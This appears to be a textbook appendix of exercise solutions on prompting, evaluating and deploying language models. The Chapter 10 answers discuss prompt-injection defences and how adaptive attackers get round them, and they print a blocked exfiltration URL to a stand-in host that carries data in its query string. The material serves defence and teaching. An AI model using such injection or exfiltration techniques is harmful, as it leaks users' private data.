# Appendix B: Exercise solutions


Solutions give one sound answer; others can be equally good. Where an exercise asks you to run code, the numbers given are from running the modified listing.

## Chapter 1

- **1.1** (a) Regularity: it is consistent with the positional findings (Section 2.4) and with vendor guidance, but depends on model and task; per-task tests across models would strengthen it. (b) Mechanism: supported by interpretability work on induction heads (Olsson et al.); still established mainly for the models studied. (c) Tip: there is no replicated evidence; a multi-wording, multi-model test on your task would be needed even to call it a regularity for you.
- **1.2** It fails "how many prompt variants?" (one template each), "is there an uncertainty estimate?" (none reported), "is it consistent across models?" (one model) and probably "is compute matched?" Before adopting it, run both methods with four or more wordings each, on two model families, on your own task, with paired intervals.
- **1.3** With quirk spread 0.01 the single-format wrong-win rate falls to 9% and the multi-format rate rises slightly to 7%; the two designs now perform about the same, because format effects are small relative to sampling noise. Multi-format evaluation matters most when format effects are large compared with the difference you are trying to detect.

## Chapter 2

- **2.1** The content-free distribution becomes uniform (0.33 each), so calibration changes nothing and all three reviews are labelled positive again. Calibration only removes a bias that the content-free input reveals; here the content-free input shows none, even though the model is still biased on real inputs. This is why you should estimate the bias from several content-free inputs and check calibration's effect on labelled data.
- **2.2** Sample the classifier many times (for example 50) at temperature 1 on several content-free inputs and count how often each label appears; the frequencies estimate the prior. It costs dozens of calls per estimate instead of one logprob call, and the estimate is noisy for rare labels, but it only needs to be done once per prompt template.
- **2.3** Random filler is easy to ignore, while a contract is full of similar-looking clauses, so the real task has strong distractors; and a needle probe tests retrieval of one stated fact, while the real task may need reasoning across clauses or noticing an absence. Rebuild the probe with real contracts as context, planted clauses that resemble their neighbours, and questions that require combining two clauses.

## Chapter 3

- **3.1** Tokens are processed left to right, so the emails' representations are built before any later instruction is seen. An instruction placed first shapes how the emails are read; one placed after can only influence the answer tokens, after any injected text has already been processed as part of the context. Restating it at the end as well is reasonable.
- **3.2** With fidelity 0.6, belief after k consistent examples is 0.6, 0.69, 0.77, ... and one misleading example costs 10 points after 1 example, 4.9 after 5 and 0.8 after 10. About 10 consistent examples are needed before one misleading example costs less than one point. Noisy examples are weak evidence, so noisy few-shot sets need many more examples to pin down the task, and a few bad examples do much more harm.
- **3.3** The examples are consistent with at least two tasks: "extract company names" and "extract technology company names". The model inferred the narrower one. Add examples that discriminate: a hospital, a bakery and a law firm extracted; a technology product name (not a company) not extracted; and a passage with no company at all.

## Chapter 4

- **4.1** "Find every deadline in this contract: a date by which a party must do something. Ignore dates that only record events (signing, effective date) unless an obligation is tied to them. Resolve relative deadlines ('30 days after delivery') against the dates given. Before answering, check that each deadline names the obligated party. Output a list of \{date, party, obligation, clause\}." The output format and the definition are requirements; the step order is not.
- **4.2** Reasoning traces do not reliably mention what influenced the answer (Section 4.5): a rule can drive behaviour without being mentioned, and a mentioned rule may be a rationalisation. Instead, ablate: remove or alter one rule at a time and measure the change in behaviour on a test set designed to exercise it (AP Ch. 3).
- **4.3** Greedy stops because every remaining single upgrade would exceed the budget, even though a different combination fits. Exhaustive search over the 64 policies finds lookup none, policy low, multi-step high: 0.924 accuracy at 2,370 tokens. In general, treat it as a multiple-choice knapsack problem and solve it by dynamic programming or exhaustive search when the number of classes is small.

## Chapter 5

- **5.1** Coverage counts a question as solved if any sample is right, but best-of-n must pick that sample, and verifier-fooling wrong answers outrank it. Narrow the gap by improving the verifier where it is fooled, by combining verifier score with voting among top candidates, or by capping n near the measured peak.
- **5.2** With errors spread evenly (0.34 to the main wrong answer), no wrong answer beats the correct one at p = 0.30, so voting helps the hard questions: they rise from 31% to 53% at 45 samples, and the whole set reaches 91%. Voting amplifies whatever answer is most likely; it helps when that is the right one.
- **5.3** A same-model judge has self-preference and the usual position and length biases (Chapter 13), and best-of-32 multiplies the chance that a judge-fooling answer appears (Section 5.3). Cheaper and safer: one sample at higher reasoning effort, or two or three candidates compared pairwise in both orders by a judge from a different model family, with a rubric.

## Chapter 6

- **6.1** Threshold 0.6 is the cheapest setting whose accuracy (95.4%) is at least the large model's (94.2%), at cost 4.14 instead of 15. Before shipping, check the result on fresh held-out data with a confidence interval on the accuracy difference, check that the small model's confidence is stable across request types and over time, and plan to re-calibrate after any model update.
- **6.2** Break-even = (2 − 1) / (2 − 0.1) ≈ 52.6%. The 1-hour lifetime is still better when requests sharing a prefix arrive more than 5 minutes apart but within an hour, so that the 5-minute cache would almost never hit.
- **6.3** Send router-assigned "easy" requests through a cascade: the weak model answers with a confidence signal, and low-confidence answers escalate. Hard requests the router misjudged are often caught because the weak model is unsure on them. The combined design costs the router call, the weak model on 40% of traffic, and the strong model on escalations plus the 60% routed directly; measure how many of the 5% the cascade catches.

## Chapter 7

- **7.1** Keeping the oldest 20% helps if key facts cluster early, as they did in the listing, but it is a guess about where facts are; facts found mid-task are still lost. Compaction keeps facts wherever they appear, and in a real task it can also keep decisions and reasons that do not sit in any one tool result.
- **7.2** Preserve: the customer's identity and verified status; the problem in their words; every promise made and its deadline; actions taken and their results; open questions; decisions and their reasons; anything the customer asked not to be done. Format: a fixed set of headed lists of short dated lines, carried forward verbatim and updated, never rewritten as prose.
- **7.3** It is likely to help if the work splits into independent parts (reviewing many files, investigating several hypotheses in parallel). It will mainly multiply cost for tightly coupled edits where each step depends on the last. A cheaper first experiment: keep one agent and add a single sub-agent for one parallelisable step (such as searching the codebase), then compare success and cost per success.

## Chapter 8

- **8.1** Two strips give about 11.5-pixel footnote text (3,102 tokens), just short of 12. Three strips give about 13.9 pixels for 4,536 tokens, so three is the smallest number that meets the target; four strips give the same legibility for slightly fewer tokens (4,480) because of rounding in the patch grid.
- **8.2** Overlay a visible number on each table row (and on the edit control for each row). In the text, give a structured list mapping numbers to each row's key fields, and ask the model to answer with the row number and the field it will change. Check the answer by confirming the number exists and that its key fields match the user's request before acting.
- **8.3** Sample densely around scene changes detected from frame differences, and around moments the transcript indicates a slide change ("as you can see here", "next slide"). Test on recorded meetings with labelled key slides, comparing recall of key slides and token cost against uniform sampling.

## Chapter 9

- **9.1** "Customers compare options, and we help them decide well, but we cannot verify competitors' current prices or features, and getting them wrong could mislead customers or create legal risk. So describe our own products accurately, and when asked about a competitor, acknowledge the question, say you can't speak to their current offering, and explain the relevant features of ours. Case A: 'Is your plan cheaper than X's?' Give our price; say you can't confirm X's current price. Case B: 'I use X's export format; can you import it?' Answer factually about our import support, naming the format. Case C: 'Is X a scam?' Decline to characterise them; offer to explain how our product works."
- **9.2** H1 becomes "ok" and S1 "one-sided" (it now has a fires test but no near test). The new rule P4 is one-sided, and the report adds "Check precedence: t10 fires same-priority rules ['P2', 'P4']", telling you the specification must say how a refund over 200 for a delayed order is handled.
- **9.3** Value trade-off: "When news is bad, completeness and kindness matter more than brevity: say what happened, what it means for them and what happens next, in a warm, plain tone." Contrasting pair: "Your claim was denied." versus "I'm sorry, your claim wasn't approved, because the policy excludes flood damage. You can appeal within 30 days, and I can walk you through it." Stability tests: bad news delivered at turn 30 of a long conversation, and bad news delivered after the user has been rude.

## Chapter 10

- **10.1** (a) Prompt layer; an adaptive attacker writes injections that do not look like instructions or that claim higher authority. (b) Prompt layer (spotlighting by encoding); attackers can craft payloads that survive or exploit decoding, and Nasr et al. show adaptive attacks defeat such defences. (c) System layer; it can be defeated only by getting the person to approve (social engineering) or by finding an exfiltration path that is not email, so pair it with allow-listing on other outbound channels.
- **10.2** Adding a policy with no entry for `http_get.url` (deny tainted) gives "BLOCKED http_get.url: tainted value 'https://evil.example/?d=Q3prices' not allowed here". A read-only GET is dangerous because the URL itself can carry data out: the attacker's server logs whatever is encoded in the query string.
- **10.3** Issues are untrusted; the agent has private access (repository secrets) and two ways out (shell network access, pushing). Design: the issue-reading step runs in a quarantined sub-agent with no shell or push tools and returns a tagged summary; the coding agent runs in a sandbox with no network by default and no secrets; pushes go to a branch and need a person's approval showing the diff; commands derived from issue text are blocked or held; all actions are logged with provenance.

## Chapter 11

- **11.1** Generate and select: simple instruction tasks; fails when good prompts are far from the initial proposals. Model as optimiser: tasks with a smooth score landscape; can chase noise in small dev sets. Textual gradients: tasks where failures have clear, describable causes; can overfit to individual failures. Evolution: open-ended search with many evaluations; costly and slow. Program compilation: multi-stage pipelines; needs a reliable end-to-end metric and enough data. Reflective evolution: expensive rollouts with informative traces; depends on the reflection model reading traces well.
- **11.2** Without clashes, all three strategies solve the problem in all 50 runs. Pareto selection earns its bookkeeping when the landscape has traps: components that help some examples while blocking others. Real prompt landscapes often do, so it is a sensible default, but on simple problems it adds nothing.
- **11.3** Treat it as suspicious: it looks like the optimiser has found a quirk of the judge or of the validation set (rewarding the word "policy"). Test by ablating the sentence and comparing on the locked test set and on fresh items, and by checking whether the judge rewards the word regardless of correctness. Drop it unless the gain survives on fresh data with a judge-independent metric.

## Chapter 12

- **12.1** With no markup, the distilled model saves the cached prefix's cost (12,000 × 0.1 tokens, or 0.0012 units per request) and pays 1,333 units a month for training, so it breaks even at about 1.1 million requests a month; at 2 million it costs 8,333 against 9,400.
- **12.2** Prices change, and retrieval reads the current price list on each request, with a citation; fine-tuning bakes in prices as of training, cannot be updated without retraining, and is unreliable for exact recall of many specific facts. A fine-tuned model may also state old prices confidently, which is worse than admitting it does not know.
- **12.3** Refusals or safety behaviour on out-of-scope requests (test with the safety regression suite); calibration or abstention (test reliability of stated confidence and the abstention rate on unanswerable items); rare but important flags, such as the missing-laterality flag in the worked example (test with targeted cases for every flag the specification requires).

## Chapter 13

- **13.1** A single random order turns the bias into noise: it does not favour one system on average, but it adds variance and can flip close comparisons (as in the Section 13.3 listing). Score both orders, count consistent preferences only, and report the judge's first-position rate alongside results.
- **13.2** With no position bias, both runs place A last and B third, but C and D (true strengths 0.9 and 0.8) swap places between runs: their gap is smaller than the sampling noise with 300 comparisons. Scoring both orders is essential when the judge is biased; when it is not, the main issue is sample size, and bootstrap intervals would show that C and D cannot be separated.
- **13.3** (1) Contamination: the model has seen the public benchmark (test with an ordering or completion test, and with perturbed public items). (2) Distribution shift: the new items are harder or different in style (have experts rate difficulty blind, or check an uncontaminated older model on both sets). (3) Overfitting of the prompt or system to the public benchmark through repeated tuning (check whether earlier prompt versions show a smaller gap).

## Chapter 14

- **14.1** "With one persona wording on one model, accuracy on [benchmark] rose by 5 points on 300 items (interval needed). Whether persona prompting improves reasoning in general, on other wordings, models or tasks, was not tested."
- **14.2** With no variant effects, the naive interval's coverage is close to the nominal 95% for every design (93 to 95% in the run), and the real spread matches the naive standard error. Wordings can be ignored only when they genuinely do not matter, which you can check by measuring the spread across wordings directly.
- **14.3** Answers will vary. The model snapshot is often hardest for hosted models whose names stay fixed while behaviour changes; record the date and any version identifier the provider returns, and keep raw outputs so that results can be compared later.
